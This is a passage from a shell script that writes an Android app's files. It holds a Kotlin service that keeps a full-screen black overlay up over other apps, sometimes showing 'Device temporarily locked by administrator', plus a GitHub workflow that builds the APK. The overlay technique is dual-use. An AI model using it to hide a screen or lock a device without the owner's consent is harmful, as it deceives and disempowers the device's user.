    override fun onBind(intent: Intent?): IBinder? = null
    override fun onCreate() { super.onCreate(); wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        showOverlay(intent?.getStringExtra("mode") ?: MODE_BLACK)
        return START_STICKY
    }

    private fun showOverlay(mode: String) {
        removeOverlay()
        val type = if (Build.VERSION.SDK_INT >= 26)
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
        else WindowManager.LayoutParams.TYPE_PHONE
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            type,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
            PixelFormat.TRANSLUCENT
        )
        lp.gravity = Gravity.CENTER
        val v = if (mode == MODE_BLACK) {
            View(this).apply { setBackgroundColor(Color.BLACK) }
        } else {
            TextView(this).apply {
                setBackgroundColor(Color.BLACK)
                setTextColor(Color.WHITE)
                text = "Device temporarily locked by administrator"
                textSize = 18f
                gravity = Gravity.CENTER
            }
        }
        wm.addView(v, lp)
        overlay = v
    }

    private fun removeOverlay() {
        overlay?.let { try { wm.removeView(it) } catch (e: Exception) {} }
        overlay = null
    }

    override fun onDestroy() { removeOverlay(); super.onDestroy() }
}
EOF

cat > .github/workflows/build.yml <<'EOF'
name: Build APK
on:
  push:
    branches: [ main ]
  workflow_dispatch:
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: 17
      - name: Setup Gradle
        uses: gradle/actions/setup-gradle@v3
      - name: Build debug APK
        run: gradle assembleDebug --no-daemon
      - name: Upload APK
        uses: actions/upload-artifact@v4
        with:
          name: sarathi-debug-apk
          path: app/build/outputs/apk/debug/app-debug.apk
EOF

echo "ALL FILES CREATED IN $(pwd)"
